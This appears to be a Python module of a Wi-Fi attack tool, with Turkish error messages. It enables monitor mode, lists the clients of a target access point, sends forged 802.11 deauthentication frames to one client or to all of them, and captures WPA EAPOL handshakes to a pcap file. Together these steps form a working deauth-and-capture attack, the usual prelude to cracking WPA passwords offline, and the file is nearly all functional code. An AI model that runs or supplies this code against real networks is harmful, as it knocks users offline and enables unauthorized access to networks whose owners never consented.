import sys
import time
import struct
import subprocess
import os
import signal
from typing import List, Tuple, Optional


SCAPY_AVAILABLE = False
try:
    from scapy.all import RadioTap, Dot11, Dot11Deauth, Dot11Elt, sendp, sniff, conf
    from scapy.layers.dot11 import Dot11Beacon, Dot11ProbeResp
    SCAPY_AVAILABLE = True
except ImportError:
    pass

MONITOR_AVAILABLE = False
if sys.platform != "win32":
    try:
        r = subprocess.run(["which", "airmon-ng"], capture_output=True, text=True, timeout=3)
        MONITOR_AVAILABLE = r.returncode == 0
    except Exception:
        pass


def _run(cmd: list, timeout: float = 10) -> Tuple[int, str, str]:
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return r.returncode, r.stdout.strip(), r.stderr.strip()
    except Exception as e:
        return -1, "", str(e)


def _channel_hopper(interface: str, channels: List[int], stop_event):
    idx = 0
    while not stop_event.is_set():
        ch = channels[idx % len(channels)]
        _run(["iw", "dev", interface, "set", "channel", str(ch)], timeout=3)
        idx += 1
        time.sleep(0.5)


def enable_monitor_mode(interface: str) -> Tuple[bool, str, str]:
    if not MONITOR_AVAILABLE:
        return False, "", "airmon-ng bulunamadi. apt install aircrack-ng"
    code, out, err = _run(["sudo", "airmon-ng", "start", interface], timeout=10)
    if code == 0:
        for line in out.splitlines():
            if "monitor mode enabled" in line.lower() or "(monitor mode enabled" in line.lower():
                return True, interface + "mon", out
            if "monitor mode" in line.lower():
                parts = line.split()
                for p in parts:
                    if "mon" in p.lower() or "wlan" in p.lower():
                        return True, p.strip(), out
        for iface in ["wlan0mon", interface + "mon", "mon0"]:
            c, o, _ = _run(["iwconfig", iface], timeout=3)
            if c == 0 and "Monitor" in o:
                return True, iface, out
        return True, interface, "monitor mod deneniyor..."
    if "already" in err.lower() or "already" in out.lower():
        return True, interface, out
    return False, interface, err or out


def disable_monitor_mode(interface: str):
    base = interface.replace("mon", "")
    _run(["sudo", "airmon-ng", "stop", interface], timeout=5)
    _run(["sudo", "ip", "link", "set", base, "up"], timeout=5)
    _run(["sudo", "iw", "dev", base, "set", "type", "managed"], timeout=5)


def scan_clients(interface: str, bssid: str, duration: int = 15) -> List[str]:
    if not SCAPY_AVAILABLE:
        return []
    clients = set()
    start = time.monotonic()

    def _cb(pkt):
        if time.monotonic() - start > duration:
            return
        if pkt.haslayer(Dot11):
            addr1 = pkt[Dot11].addr1
            addr2 = pkt[Dot11].addr2
            bssid_upper = bssid.upper()
            if addr1 and addr1.upper() == bssid_upper and addr2 and addr2.upper() != bssid_upper:
                clients.add(addr2.upper())
            if addr2 and addr2.upper() == bssid_upper and addr1 and addr1.upper() != bssid_upper:
                clients.add(addr1.upper())

    try:
        sniff(iface=interface, prn=_cb, timeout=duration, store=0, monitor=True)
    except Exception:
        pass
    return sorted(clients)


def send_deauth(interface: str, bssid: str, client: Optional[str] = None, count: int = 20, interval: float = 0.1):
    if not SCAPY_AVAILABLE:
        raise RuntimeError("scapy kurulu degil. pip install scapy")

    bssid_bytes = bytes.fromhex(bssid.replace(":", "").replace("-", ""))
    if len(bssid_bytes) != 6:
        raise ValueError(f"Gecersiz BSSID: {bssid}")

    if client:
        client_bytes = bytes.fromhex(client.replace(":", "").replace("-", ""))
        if len(client_bytes) != 6:
            raise ValueError(f"Gecersiz client MAC: {client}")
        broadcast = client_bytes
    else:
        broadcast = b"\xff\xff\xff\xff\xff\xff"

    packets_sent = 0
    for i in range(count):
        pkt = RadioTap() / Dot11(type=0, subtype=12, addr1=broadcast, addr2=bssid_bytes, addr3=bssid_bytes) / Dot11Deauth(reason=7)
        sendp(pkt, iface=interface, verbose=0, count=1)
        packets_sent += 1
        time.sleep(interval)

    return packets_sent


def capture_handshake(interface: str, bssid: str, output_file: str, duration: int = 60, channel: int = 0):
    if not SCAPY_AVAILABLE:
        raise RuntimeError("scapy kurulu degil. pip install scapy")

    if channel > 0:
        _run(["iw", "dev", interface, "set", "channel", str(channel)], timeout=3)

    bssid_filter = bssid.replace(":", "").replace("-", "").lower()

    def _is_eapol(pkt):
        if pkt.haslayer(Dot11) and pkt.type == 2:
            if pkt.haslayer("EAPOL"):
                a1 = pkt.addr1.replace(":", "").lower() if hasattr(pkt, 'addr1') else ""
                a2 = pkt.addr2.replace(":", "").lower() if hasattr(pkt, 'addr2') else ""
                if bssid_filter in (a1, a2):
                    return True
        return False

    pkts = sniff(iface=interface, lfilter=_is_eapol, timeout=duration, store=True, monitor=True)
    if len(pkts) > 0:
        from scapy.utils import wrpcap
        wrpcap(output_file, pkts)
        return len(pkts)
    return 0
